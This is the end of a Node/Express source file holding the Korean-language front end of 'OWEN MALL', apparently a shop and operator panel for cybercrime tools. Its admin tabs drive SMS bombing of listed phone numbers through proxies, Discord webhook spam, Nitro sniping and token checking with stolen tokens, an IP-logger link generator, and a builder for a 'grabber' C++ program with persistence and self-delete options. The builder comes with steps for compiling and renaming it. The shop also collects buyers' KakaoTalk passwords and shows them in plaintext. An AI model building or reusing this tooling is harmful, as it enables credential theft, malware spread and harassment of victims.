  ' .panel { background:var(--panel); border:1px solid var(--border); border-radius:10px; padding:16px; margin-bottom:16px; }',
  ' label { display:block; font-size:13px; color:var(--muted); margin-bottom:4px; }',
  ' input, textarea { width:100%; background:#0a0c0f; border:1px solid var(--border); color:var(--text); border-radius:6px; padding:8px 10px; font-size:13px; margin-bottom:12px; }',
  ' textarea { min-height:80px; font-family:ui-monospace,monospace; }',
  ' button.primary { background:var(--accent); color:#fff; border:none; border-radius:6px; padding:8px 14px; cursor:pointer; font-size:13px; font-weight:600; }',
  ' button.secondary { background:transparent; color:var(--text); border:1px solid var(--border); border-radius:6px; padding:8px 14px; cursor:pointer; font-size:13px; }',
  ' .row { display:flex; gap:10px; flex-wrap:wrap; align-items:center; }',
  ' .stats { display:flex; gap:16px; margin:12px 0; }',
  ' .stat { font-size:13px; color:var(--muted); }',
  ' .stat b { color:var(--text); display:block; font-size:18px; }',
  ' .log { background:#08090b; border:1px solid var(--border); border-radius:6px; padding:10px; font-family:ui-monospace,monospace; font-size:12px; max-height:260px; overflow-y:auto; white-space:pre-wrap; }',
  ' .grid { display:grid; grid-template-columns:repeat(auto-fit,minmax(240px,1fr)); gap:14px; }',
  ' .card { background:var(--panel); border:1px solid var(--border); border-radius:10px; padding:16px; }',
  ' .card h3 { margin:0 0 8px; font-size:15px; }',
  ' .price { color:var(--accent); font-weight:700; font-size:17px; margin:6px 0; }',
  ' .desc { color:var(--muted); font-size:12px; min-height:36px; margin-bottom:10px; }',
  ' .hidden { display:none; }',
  ' .toast { position:fixed; bottom:20px; right:20px; background:var(--panel); border:1px solid var(--border); padding:10px 14px; border-radius:8px; font-size:13px; z-index:999; }',
  ' .toast.err { border-color:var(--err); color:var(--err); }',
  ' .toast.ok { border-color:var(--ok); color:var(--ok); }',
  '</style>',
  '</head>',
  '<body>',
  '<header>',
  ' <h1>OWEN MALL <span class="badge">6767</span></h1>',
  ' <div class="row">',
  ' <span id="authStatus" class="badge">로그아웃됨</span>',
  ' <button id="logoutBtn" class="secondary hidden">로그아웃</button>',
  ' </div>',
  '</header>',
  '<nav id="tabs">',
  ' <button data-tab="shop">상점</button>',
  ' <button data-tab="login" class="active">로그인</button>',
  ' <button data-tab="orders" data-admin="1">주문관리</button>',
  ' <button data-tab="products" data-admin="1">상품관리</button>',
  ' <button data-tab="sms" data-admin="1">문자</button>',
  ' <button data-tab="webhook" data-admin="1">웹훅</button>',
  ' <button data-tab="nitro" data-admin="1">니트로</button>',
  ' <button data-tab="token" data-admin="1">토큰검사</button>',
  ' <button data-tab="grabber" data-admin="1">그랩퍼</button>',
  ' <button data-tab="ip" data-admin="1">IP Logger</button>',
  ' <button data-tab="accounts" data-admin="1">계정</button>',
  '</nav>',
  '<main>',
  ' <section id="tab-shop">',
  ' <h2 style="font-size:16px;margin-top:0">판매 상품</h2>',
  ' <div class="grid" id="productGrid"></div>',
  ' <div class="panel" style="margin-top:18px">',
  ' <label>구매 코드 조회 / 다운로드</label>',
  ' <input id="codeInput" placeholder="CODE-XXXXXX">',
  ' <button class="primary" id="verifyBtn">코드 조회</button>',
  ' <div class="log hidden" id="verifyOut" style="margin-top:12px"></div>',
  ' </div>',
  ' </section>',
  ' <section id="tab-login" class="active">',
  ' <div class="panel">',
  ' <label>아이디</label>',
  ' <input id="loginUser" placeholder="아이디">',
  ' <label>비밀번호</label>',
  ' <input id="loginPassword" type="password" placeholder="비밀번호">',
  ' <button class="primary" id="loginBtn">로그인</button>',
  ' </div>',
  ' <div class="panel">',
  ' <label>회원가입</label>',
  ' <input id="signupUser" placeholder="아이디 (영문/숫자 3~24)">',
  ' <input id="signupPass" type="password" placeholder="비밀번호 (6자 이상)">',
  ' <button class="secondary" id="signupBtn">회원가입</button>',
  ' </div>',
  ' </section>',
  ' <section id="tab-orders">',
  ' <div class="panel">',
  ' <div class="row" style="justify-content:space-between">',
  ' <label>주문 목록</label>',
  ' <button class="secondary" id="refreshOrders">새로고침</button>',
  ' </div>',
  ' <div class="log" id="orderList">-</div>',
  ' </div>',
  ' <div class="panel">',
  ' <label>첨부파일 업로드</label>',
  ' <input id="upId" placeholder="상품 id (예: grabber)">',
  ' <input id="upFile" type="file">',
  ' <button class="primary" id="uploadBtn">업로드 후 상품에 연결</button>',
  ' <div class="log hidden" id="uploadOut" style="margin-top:12px"></div>',
  ' </div>',
  ' <div class="panel">',
  ' <label>상품 추가</label>',
  ' <div class="row">',
  ' <div style="flex:1"><input id="npId" placeholder="id"></div>',
  ' <div style="flex:1"><input id="npName" placeholder="이름"></div>',
  ' <div style="flex:1"><input id="npPrice" type="number" placeholder="가격"></div>',
  ' </div>',
  ' <input id="npDesc" placeholder="설명">',
  ' <label><input id="npReq" type="checkbox"> 카톡 계정 입력 받기</label>',
  ' <button class="primary" id="addProductBtn">상품 등록</button>',
  ' </div>',
  ' </section>',
  ' <section id="tab-products">',
  ' <div class="panel">',
  ' <div class="row" style="justify-content:space-between">',
  ' <label>상품 정보 편집</label>',
  ' <button class="secondary" id="refreshProducts">새로고침</button>',
  ' </div>',
  ' <div id="productAdmin" class="log">-</div>',
  ' </div>',
  ' </section>',
  ' <section id="tab-sms">',
  ' <div class="panel">',
  ' <div class="row">',
  ' <div style="flex:1"><label>Target 전화번호 (한 줄씩)</label><textarea id="smsTargets"></textarea></div>',
  ' <div style="flex:1"><label>제외할 사이트</label><textarea id="smsExclude"></textarea></div>',
  ' </div>',
  ' <div class="row">',
  ' <div style="flex:1"><label>딜레이(ms)</label><input id="smsDelay" type="number" value="500"></div>',
  ' <div style="flex:1"><label>스레드</label><input id="smsThreads" type="number" value="4"></div>',
  ' <div style="flex:1"><label>실행 시간(시간)</label><input id="smsHours" type="number" value="0"></div>',
  ' </div>',
  ' <label>Proxies</label><textarea id="smsProxies"></textarea>',
  ' <div class="stats"><div class="stat"><b id="smsOk">0</b>성공</div><div class="stat"><b id="smsFail">0</b>실패</div><div class="stat"><b id="smsTotal">0</b>합계</div></div>',
  ' <div class="row">',
  ' <button class="primary" data-start="sms">시작</button>',
  ' <button class="secondary" data-stop="sms">중지</button>',
  ' <button class="secondary" data-clear-log="sms">로그 지우기</button>',
  ' </div>',
  ' </div>',
  ' <div class="panel"><label>SMS Log</label><div class="log" id="smsLog"></div></div>',
  ' </section>',
  ' <section id="tab-webhook">',
  ' <div class="panel">',
  ' <label>URLs (한 줄씩)</label><textarea id="whUrls"></textarea>',
  ' <label>메시지 (한 줄씩)</label><textarea id="whMessages"></textarea>',
  ' <div class="row">',
  ' <div style="flex:1"><label>횟수</label><input id="whCount" type="number" value="1"></div>',
  ' <div style="flex:1"><label>스레드</label><input id="whThreads" type="number" value="4"></div>',
  ' <div style="flex:1"><label>임베드</label><input id="whEmbed" type="checkbox"></div>',
  ' </div>',
  ' <div class="row">',
  ' <button class="primary" data-start="webhook">스팸</button>',
  ' <button class="secondary" data-stop="webhook">중지</button>',
  ' <button class="secondary" data-clear-log="webhook">로그 지우기</button>',
  ' </div>',
  ' </div>',
  ' <div class="panel"><label>Webhook Log</label><div class="log" id="whLog"></div></div>',
  ' </section>',
  ' <section id="tab-nitro">',
  ' <div class="panel">',
  ' <label>Tokens</label><textarea id="nitroTokens"></textarea>',
  ' <label>채널 IDs</label><textarea id="nitroChannels"></textarea>',
  ' <label>키워드</label><input id="nitroKeyword">',
  ' <div class="row">',
  ' <button class="primary" data-start="nitro">켜기</button>',
  ' <button class="secondary" data-stop="nitro">끄기</button>',
  ' <button class="secondary" data-clear-log="nitro">로그 지우기</button>',
  ' </div>',
  ' </div>',
  ' <div class="panel"><label>Nitro Log</label><div class="log" id="nitroLog"></div></div>',
  ' </section>',
  ' <section id="tab-token">',
  ' <div class="panel">',
  ' <label>Tokens</label><textarea id="tcTokens"></textarea>',
  ' <label><input id="tcPayment" type="checkbox"> 결제수단 확인</label>',
  ' <div class="row">',
  ' <button class="primary" data-start="token">검사</button>',
  ' <button class="secondary" data-clear-log="token">로그 지우기</button>',
  ' </div>',
  ' </div>',
  ' <div class="panel"><label>Token Log</label><div class="log" id="tokenLog"></div></div>',
  ' </section>',
  ' <section id="tab-grabber">',
  ' <div class="panel">',
  ' <label>디스코드 웹훅 주소</label><input id="grabberWebhook">',
  ' <label>파일 이름</label><input id="grabberName" value="grabber">',
  ' <label><input id="grabberPersist" type="checkbox"> 재부팅 시 자동 실행</label>',
  ' <label><input id="grabberSelfDelete" type="checkbox"> 실행 후 자동 삭제</label>',
  ' <div class="row" style="margin-top:12px"><button class="primary" id="grabberBuild">파일 만들기 (grabber.cpp)</button></div>',
  ' </div>',
  ' <div class="panel"><label>안내</label><div class="log">1. 주소 넣기\n2. 파일 만들기 → grabber.cpp 다운로드\n3. 깃허브 저장소에 올리기\n4. Actions → 1분 후 exe 다운로드\n5. 이름 바꿔서 사용</div></div>',
  ' </section>',
  ' <section id="tab-ip">',
  ' <div class="panel">',
  ' <label>이동할 URL</label><input id="ipUrl">',
  ' <label>알림 웹훅</label><input id="ipWebhook">',
  ' <button class="primary" id="ipCreate">생성</button>',
  ' </div>',
  ' <div class="panel">',
  ' <div class="row" style="justify-content:space-between">',
  ' <label>링크 목록</label>',
  ' <div class="row">',
  ' <button class="secondary" id="ipRefresh">새로고침</button>',
  ' <button class="secondary" id="ipClear">로그 지우기</button>',
  ' </div>',
  ' </div>',
  ' <div class="stats"><div class="stat"><b id="ipTotal">0</b>총 방문</div></div>',
  ' <div class="log" id="ipList">-</div>',
  ' </div>',
  ' </section>',
  ' <section id="tab-accounts">',
  ' <div class="panel"><label>계정 목록</label><div class="log" id="acctList">로그인 필요</div></div>',
  ' <div class="panel">',
  ' <label>새 관리자 계정</label>',
  ' <div class="row">',
  ' <div style="flex:1"><input id="newAcctUser" placeholder="아이디"></div>',
  ' <div style="flex:1"><input id="newAcctPass" placeholder="비밀번호"></div>',
  ' <div style="flex:1"><input id="newAcctRole" placeholder="admin / owner" value="admin"></div>',
  ' </div>',
  ' <button class="primary" id="createAcctBtn">계정 생성</button>',
  ' </div>',
  ' <div class="panel">',
  ' <label>비밀번호 변경</label>',
  ' <div class="row">',
  ' <div style="flex:1"><input id="chgUser" placeholder="아이디"></div>',
  ' <div style="flex:1"><input id="chgPass" placeholder="새 비밀번호"></div>',
  ' </div>',
  ' <button class="secondary" id="changePassBtn">변경</button>',
  ' </div>',
  ' <div class="panel"><label>자동화 키</label><div class="log" id="autoKeys">로그인 필요</div></div>',
  ' </section>',
  '</main>',
  '<div id="toast" class="toast hidden"></div>',
  '<script>',
  'let adminToken = sessionStorage.getItem("adminToken") || "";',
  'let adminRole = sessionStorage.getItem("adminRole") || "";',
  'function toast(msg, ok) {',
  ' const t = document.getElementById("toast");',
  ' t.textContent = msg;',
  ' t.className = "toast " + (ok === false ? "err" : "ok");',
  ' t.classList.remove("hidden");',
  ' clearTimeout(t._t);',
  ' t._t = setTimeout(function () { t.classList.add("hidden"); }, 3000);',
  '}',
  'function applyRole(role) {',
  ' const isAdm = role === "owner" || role === "admin";',
  ' document.querySelectorAll("nav button").forEach(function (b) {',
  ' if (b.dataset.admin === "1") b.classList.toggle("hidden", !isAdm);',
  ' });',
  '}',
  'async function api(path, opts) {',
  ' opts = opts || {};',
  ' const headers = Object.assign({ "Content-Type": "application/json" }, opts.headers || {});',
  ' if (adminToken) headers["x-admin-token"] = adminToken;',
  ' const res = await fetch(path, Object.assign({}, opts, { headers: headers }));',
  ' if (res.status === 401 && adminToken) {',
  ' adminToken = "";',
  ' adminRole = "";',
  ' sessionStorage.removeItem("adminToken");',
  ' sessionStorage.removeItem("adminRole");',
  ' setAuthUI(false);',
  ' applyRole("");',
  ' switchTab("login");',
  ' throw new Error("세션 만료 — 다시 로그인");',
  ' }',
  ' const ct = res.headers.get("content-type") || "";',
  ' if (!res.ok) throw new Error(res.status + " " + await res.text());',
  ' if (ct.indexOf("json") === -1) throw new Error(res.status + " non-json response");',
  ' return res.json();',
  '}',
  'function setAuthUI(on) {',
  ' document.getElementById("authStatus").textContent = on ? "로그인됨" : "로그아웃됨";',
  ' document.getElementById("logoutBtn").classList.toggle("hidden", !on);',
  '}',
  'function switchTab(tab) {',
  ' document.querySelectorAll("section").forEach(function (s) { s.classList.remove("active"); });',
  ' document.querySelectorAll("nav button").forEach(function (b) { b.classList.remove("active"); });',
  ' const sec = document.getElementById("tab-" + tab);',
  ' if (sec) sec.classList.add("active");',
  ' document.querySelectorAll("nav button").forEach(function (b) {',
  ' if (b.dataset.tab === tab) b.classList.add("active");',
  ' });',
  ' if (tab === "orders") refreshOrders();',
  ' if (tab === "products") refreshProductAdmin();',
  ' if (tab === "ip") refreshLinks();',
  ' if (tab === "accounts") refreshAccounts();',
  ' if (tab === "shop") loadProducts();',
  '}',
  'document.querySelectorAll("nav button").forEach(function (b) {',
  ' b.addEventListener("click", function () { switchTab(b.dataset.tab); });',
  '});',
  'async function loadProducts() {',
  ' try {',
  ' const list = await api("/api/products");',
  ' const g = document.getElementById("productGrid");',
  ' g.replaceChildren();',
  ' list.forEach(function (p) {',
  ' const c = document.createElement("div");',
  ' c.className = "card";',
  ' const h = document.createElement("h3");',
  ' h.textContent = p.name;',
  ' const pr = document.createElement("div");',
  ' pr.className = "price";',
  ' pr.textContent = p.price.toLocaleString() + "원";',
  ' const d = document.createElement("div");',
  ' d.className = "desc";',
  ' d.textContent = p.desc;',
  ' c.append(h, pr, d);',
  ' let kid = null;',
  ' let kpw = null;',
  ' let knote = null;',
  ' if (p.requiresAccount) {',
  ' kid = document.createElement("input");',
  ' kid.placeholder = "카톡 아이디";',
  ' kpw = document.createElement("input");',
  ' kpw.placeholder = "카톡 비밀번호";',
  ' kpw.type = "password";',
  ' knote = document.createElement("input");',
  ' knote.placeholder = "요청 메모 (선택)";',
  ' c.append(kid, kpw, knote);',
  ' }',
  ' const b = document.createElement("button");',
  ' b.className = "primary";',
  ' b.textContent = "구매 코드 발급";',
  ' b.onclick = async function () {',
  ' try {',
  ' const body = { productId: p.id };',
  ' if (p.requiresAccount) {',
  ' body.kakaoId = kid.value.trim();',
  ' body.kakaoPw = kpw.value.trim();',
  ' body.note = knote.value.trim();',
  ' if (!body.kakaoId || !body.kakaoPw) { toast("카톡 아이디/비번을 넣어", false); return; }',
  ' }',
  ' const o = await api("/api/order", { method: "POST", body: JSON.stringify(body) });',
  ' alert("주문번호: " + o.orderId + "\\n구매코드: " + o.code + "\\n\\n입금 후 관리자가 확인하면 운영이 시작됩니다.");',
  ' document.getElementById("codeInput").value = o.code;',
  ' toast("코드 발급 완료");',
  ' } catch (e) { toast(e.message, false); }',
  ' };',
  ' c.appendChild(b);',
  ' g.appendChild(c);',
  ' });',
  ' } catch (e) { toast(e.message, false); }',
  '}',
  'document.getElementById("verifyBtn").addEventListener("click", async function () {',
  ' const code = document.getElementById("codeInput").value.trim();',
  ' const out = document.getElementById("verifyOut");',
  ' out.classList.remove("hidden");',
  ' try {',
  ' const d = await api("/api/order/verify", { method: "POST", body: JSON.stringify({ code: code }) });',
  ' if (d.status !== "paid") { out.textContent = "상태: 입금 확인 대기중"; return; }',
  ' const wrap = document.createElement("div");',
  ' wrap.style.display = "flex";',
  ' wrap.style.gap = "8px";',
  ' wrap.style.marginTop = "10px";',
  ' const inp = document.createElement("input");',
  ' inp.placeholder = "잠금키";',
  ' inp.style.flex = "1";',
  ' inp.style.marginBottom = "0";',
  ' const btn = document.createElement("button");',
  ' btn.className = "primary";',
  ' btn.textContent = "다운로드";',
  ' btn.onclick = async function () {',
  ' const key = inp.value.trim();',
  ' if (!key) { toast("잠금키를 입력해", false); return; }',
  ' try {',
  ' const res = await fetch(d.downloadUrl, { headers: { "x-unlock-key": key } });',
  ' if (!res.ok) { toast("잠금키 불일치", false); return; }',
  ' const blob = await res.blob();',
  ' const url = URL.createObjectURL(blob);',
  ' const a = document.createElement("a");',
  ' a.href = url;',
  ' a.download = d.fileName;',
  ' document.body.appendChild(a);',
  ' a.click();',
  ' a.remove();',
  ' URL.revokeObjectURL(url);',
  ' toast("다운로드 완료: " + d.fileName);',
  ' } catch (e) { toast(e.message, false); }',
  ' };',
  ' wrap.append(inp, btn);',
  ' out.replaceChildren(document.createTextNode("파일: " + d.fileName), wrap);',
  ' } catch (e) { out.textContent = e.message; }',
  '});',
  'document.getElementById("loginBtn").addEventListener("click", async function () {',
  ' try {',
  ' const username = document.getElementById("loginUser").value.trim();',
  ' const password = document.getElementById("loginPassword").value.trim();',
  ' const r = await api("/api/login", { method: "POST", body: JSON.stringify({ username: username, password: password }) });',
  ' adminToken = r.token;',
  ' adminRole = r.role;',
  ' sessionStorage.setItem("adminToken", adminToken);',
  ' sessionStorage.setItem("adminRole", adminRole);',
  ' setAuthUI(true);',
  ' applyRole(adminRole);',
  ' switchTab("shop");',
  ' toast("로그인 성공: " + r.username);',
  ' } catch (e) { toast("실패: " + e.message, false); }',
  '});',
  'document.getElementById("signupBtn").addEventListener("click", async function () {',
  ' try {',
  ' const username = document.getElementById("signupUser").value.trim();',
  ' const password = document.getElementById("signupPass").value.trim();',
  ' const r = await api("/api/signup", { method: "POST", body: JSON.stringify({ username: username, password: password }) });',
  ' adminToken = r.token;',
  ' adminRole = r.role;',
  ' sessionStorage.setItem("adminToken", adminToken);',
  ' sessionStorage.setItem("adminRole", adminRole);',
  ' setAuthUI(true);',
  ' applyRole(adminRole);',
  ' switchTab("shop");',
  ' toast("회원가입 완료: " + r.username);',
  ' } catch (e) { toast("실패: " + e.message, false); }',
  '});',
  'document.getElementById("logoutBtn").addEventListener("click", async function () {',
  ' try { await api("/api/logout", { method: "POST" }); } catch (e) {}',
  ' adminToken = "";',
  ' adminRole = "";',
  ' sessionStorage.removeItem("adminToken");',
  ' sessionStorage.removeItem("adminRole");',
  ' setAuthUI(false);',
  ' applyRole("");',
  ' switchTab("login");',
  '});',
  'async function refreshOrders() {',
  ' try {',
  ' const list = await api("/api/admin/orders");',
  ' const el = document.getElementById("orderList");',
  ' el.replaceChildren();',
  ' list.forEach(function (o) {',
  ' const row = document.createElement("div");',
  ' let line = o.orderId + " | " + o.productName + " | " + o.status + " | " + o.code + " | key " + (o.unlockKey || "-");',
  ' if (o.by) line += " | by " + o.by;',
  ' if (o.kakaoId) line += " | kakao " + o.kakaoId + " / " + o.kakaoPw;',
  ' if (o.note) line += " | note " + o.note;',
  ' row.textContent = line;',
  ' if (!o.paid) {',
  ' const b = document.createElement("button");',
  ' b.className = "secondary";',
  ' b.textContent = "입금확인";',
  ' b.style.marginLeft = "8px";',
  ' b.onclick = async function () {',
  ' await api("/api/admin/confirm", { method: "POST", body: JSON.stringify({ orderId: o.orderId }) });',
  ' refreshOrders();',
  ' };',
  ' row.appendChild(b);',
  ' }',
  ' el.appendChild(row);',
  ' });',
  ' if (!list.length) el.textContent = "-";',
  ' } catch (e) { toast(e.message, false); }',
  '}',
  'document.getElementById("refreshOrders").addEventListener("click", refreshOrders);',
  'async function refreshProductAdmin() {',
  ' try {',
  ' const list = await api("/api/admin/products");',
  ' const el = document.getElementById("productAdmin");',
  ' el.replaceChildren();',
  ' list.forEach(function (p) {',
  ' const box = document.createElement("div");',
  ' box.style.borderBottom = "1px solid var(--border)";',
  ' box.style.padding = "10px 0";',
  ' box.style.display = "grid";',
  ' box.style.gap = "6px";',
  ' const idLine = document.createElement("div");',
  ' idLine.textContent = "id: " + p.id;',
  ' const nameIn = document.createElement("input");',
  ' nameIn.value = p.name;',
  ' nameIn.placeholder = "이름";',
  ' const priceIn = document.createElement("input");',
  ' priceIn.type = "number";',
  ' priceIn.value = p.price;',
  ' priceIn.placeholder = "가격";',
  ' const descIn = document.createElement("input");',
  ' descIn.value = p.desc;',
  ' descIn.placeholder = "설명";',
  ' const reqLabel = document.createElement("label");',
  ' reqLabel.style.marginBottom = "0";',
  ' const reqIn = document.createElement("input");',
  ' reqIn.type = "checkbox";',
  ' reqIn.checked = !!p.requiresAccount;',
  ' reqIn.style.width = "auto";',
  ' reqIn.style.marginBottom = "0";',
  ' reqLabel.append(reqIn, document.createTextNode(" 카톡 계정 입력 받기"));',
  ' const rowBtns = document.createElement("div");',
  ' rowBtns.className = "row";',
  ' const saveBtn = document.createElement("button");',
  ' saveBtn.className = "primary";',
  ' saveBtn.textContent = "저장";',
  ' saveBtn.onclick = async function () {',
  ' try {',
  ' await api("/api/admin/products/" + encodeURIComponent(p.id), {',
  ' method: "PUT",',
  ' body: JSON.stringify({',
  ' name: nameIn.value.trim(),',
  ' price: Number(priceIn.value),',
  ' desc: descIn.value.trim(),',
  ' requiresAccount: reqIn.checked',
  ' })',
  ' });',
  ' toast("저장 완료: " + p.id);',
  ' loadProducts();',
  ' } catch (e) { toast(e.message, false); }',
  ' };',
  ' const delBtn = document.createElement("button");',
  ' delBtn.className = "secondary";',
  ' delBtn.textContent = "삭제";',
  ' delBtn.onclick = async function () {',
  ' try {',
  ' await api("/api/admin/products/" + encodeURIComponent(p.id), { method: "DELETE" });',
  ' toast("삭제 완료");',
  ' refreshProductAdmin();',
  ' loadProducts();',
  ' } catch (e) { toast(e.message, false); }',
  ' };',
  ' rowBtns.append(saveBtn, delBtn);',
  ' box.append(idLine, nameIn, priceIn, descIn, reqLabel, rowBtns);',
  ' el.appendChild(box);',
  ' });',
  ' if (!list.length) el.textContent = "-";',
  ' } catch (e) { toast(e.message, false); }',
  '}',
  'document.getElementById("refreshProducts").addEventListener("click", refreshProductAdmin);',
  'document.getElementById("uploadBtn").addEventListener("click", async function () {',
  ' const id = document.getElementById("upId").value.trim();',
  ' const f = document.getElementById("upFile").files[0];',
  ' if (!id || !f) { toast("상품 id와 파일을 넣어", false); return; }',
  ' try {',
  ' const b64 = await new Promise(function (res, rej) {',
  ' const r = new FileReader();',
  ' r.onload = function () { res(String(r.result).split(",")[1]); };',
  ' r.onerror = rej;',
  ' r.readAsDataURL(f);',
  ' });',
  ' const up = await api("/api/admin/upload", { method: "POST", body: JSON.stringify({ name: f.name, mime: f.type, dataBase64: b64 }) });',
  ' await api("/api/admin/products/" + encodeURIComponent(id) + "/attach", { method: "POST", body: JSON.stringify({ fileId: up.fileId }) });',
  ' const out = document.getElementById("uploadOut");',
  ' out.classList.remove("hidden");',
  ' out.textContent = "완료 — " + id + " 에 " + f.name + " 연결됨 (" + up.size + " bytes)";',
  ' toast("업로드 + 연결 완료");',
  ' } catch (e) { toast(e.message, false); }',
  '});',
  'document.getElementById("addProductBtn").addEventListener("click", async function () {',
  ' try {',
  ' const price = Number(document.getElementById("npPrice").value);',
  ' if (!(price > 0)) { toast("가격은 0보다 커야 함", false); return; }',
  ' const body = {',
  ' id: document.getElementById("npId").value.trim(),',
  ' name: document.getElementById("npName").value.trim(),',
  ' price: price,',
  ' desc: document.getElementById("npDesc").value.trim(),',
  ' requiresAccount: document.getElementById("npReq").checked',
  ' };',
  ' await api("/api/admin/products", { method: "POST", body: JSON.stringify(body) });',
  ' toast("상품 등록 완료");',
  ' loadProducts();',
  ' refreshProductAdmin();',
  ' } catch (e) { toast(e.message, false); }',
  '});',
  'document.getElementById("grabberBuild").addEventListener("click", async function () {',
  ' try {',
  ' const webhook = document.getElementById("grabberWebhook").value.trim();',
  ' const name = document.getElementById("grabberName").value.trim() || "grabber";',
  ' const persist = document.getElementById("grabberPersist").checked;',
  ' const selfdelete = document.getElementById("grabberSelfDelete").checked;',
  ' const res = await fetch("/api/grabber", {',
  ' method: "POST",',
  ' headers: { "Content-Type": "application/json", "x-admin-token": adminToken },',
  ' body: JSON.stringify({ webhook: webhook, persist: persist, selfdelete: selfdelete })',
  ' });',
  ' if (!res.ok) throw new Error(res.status + " " + await res.text());',
  ' const blob = await res.blob();',
  ' const url = URL.createObjectURL(blob);',
  ' const a = document.createElement("a");',
  ' a.href = url;',
  ' a.download = name + ".cpp";',
  ' document.body.appendChild(a);',
  ' a.click();',
  ' a.remove();',
  ' URL.revokeObjectURL(url);',
  ' toast("다운로드 완료");',
  ' } catch (e) { toast("에러: " + e.message, false); }',
  '});',
  'async function refreshLinks() {',
  ' try {',
  ' const links = await api("/api/links");',
  ' const el = document.getElementById("ipList");',
  ' if (links.length) {',
  ' el.textContent = links.map(function (l) { return l.id + " → " + l.url + " (" + l.visits + "회)"; }).join("\\n");',
  ' } else {',
  ' el.textContent = "-";',
  ' }',
  ' document.getElementById("ipTotal").textContent = links.reduce(function (a, b) { return a + b.visits; }, 0);',
  ' } catch (e) {}',
  '}',
  'document.getElementById("ipCreate").addEventListener("click", async function () {',
  ' try {',
  ' const r = await api("/api/links", { method: "POST", body: JSON.stringify({ url: document.getElementById("ipUrl").value.trim(), webhook: document.getElementById("ipWebhook").value.trim() }) });',
  ' toast("생성: " + r.shortUrl);',
  ' refreshLinks();',
  ' } catch (e) { toast("에러: " + e.message, false); }',
  '});',
  'document.getElementById("ipRefresh").addEventListener("click", refreshLinks);',
  'document.getElementById("ipClear").addEventListener("click", async function () {',
  ' try { await api("/api/iplogs", { method: "DELETE" }); refreshLinks(); } catch (e) {}',
  '});',
  'async function refreshAccounts() {',
  ' try {',
  ' const info = await api("/api/admin/info");',
  ' document.getElementById("acctList").textContent = info.accounts.map(function (a) {',
  ' return a.username + " | " + a.role + " | " + new Date(a.createdAt).toLocaleString();',
  ' }).join("\\n");',
  ' const h = Math.floor(info.nextRotationMs / 3600000);',
  ' const m = Math.floor((info.nextRotationMs % 3600000) / 60000);',
  ' document.getElementById("autoKeys").textContent = "문자 키: " + info.smsPassword + "\\n토큰 키: " + info.tokenPassword + "\\n다음 회전: " + h + "시간 " + m + "분";',
  ' } catch (e) {',
  ' document.getElementById("acctList").textContent = "로그인 필요";',
  ' document.getElementById("autoKeys").textContent = "로그인 필요";',
  ' }',
  '}',
  'document.getElementById("createAcctBtn").addEventListener("click", async function () {',
  ' try {',
  ' const body = {',
  ' username: document.getElementById("newAcctUser").value.trim(),',
  ' password: document.getElementById("newAcctPass").value.trim(),',
  ' role: document.getElementById("newAcctRole").value.trim()',
  ' };',
  ' await api("/api/admin/accounts", { method: "POST", body: JSON.stringify(body) });',
  ' toast("계정 생성 완료");',
  ' refreshAccounts();',
  ' } catch (e) { toast(e.message, false); }',
  '});',
  'document.getElementById("changePassBtn").addEventListener("click", async function () {',
  ' try {',
  ' const body = {',
  ' username: document.getElementById("chgUser").value.trim(),',
  ' password: document.getElementById("chgPass").value.trim()',
  ' };',
  ' await api("/api/admin/password", { method: "POST", body: JSON.stringify(body) });',
  ' toast("비밀번호 변경 완료");',
  ' } catch (e) { toast(e.message, false); }',
  '});',
  'document.querySelectorAll("[data-start]").forEach(function (b) {',
  ' b.addEventListener("click", async function () {',
  ' try { await api("/api/job/" + b.dataset.start + "/start", { method: "POST", body: "{}" }); toast(b.dataset.start + " 시작"); } catch (e) { toast("에러: " + e.message, false); }',
  ' });',
  '});',
  'document.querySelectorAll("[data-stop]").forEach(function (b) {',
  ' b.addEventListener("click", async function () {',
  ' try { await api("/api/job/" + b.dataset.stop + "/stop", { method: "POST" }); toast(b.dataset.stop + " 중지"); } catch (e) {}',
  ' });',
  '});',
  'document.querySelectorAll("[data-clear-log]").forEach(function (b) {',
  ' b.addEventListener("click", async function () {',
  ' try { await api("/api/job/" + b.dataset.clearLog + "/log", { method: "DELETE" }); toast("로그 삭제"); } catch (e) {}',
  ' });',
  '});',
  'applyRole(adminRole);',
  'if (adminToken) { setAuthUI(true); switchTab("shop"); } else { switchTab("login"); loadProducts(); }',
  '</script>',
  '</body>',
  '</html>'
].join('\n');

/* ── 라우트 ── */
app.get('/', (req, res) => res.type('html').send(HTML));
app.use((err, req, res, next) => {
  console.error('[err]', err.message);
  if (res.headersSent) return next(err);
  res.status(500).json({ error: 'internal error' });
});

const server = app.listen(PORT, HOST, () => console.log('[STARTUP] OWEN MALL on ' + HOST + ':' + PORT));
server.on('error', (e) => { console.error('[SERVER ERR]', e); process.exit(1); });

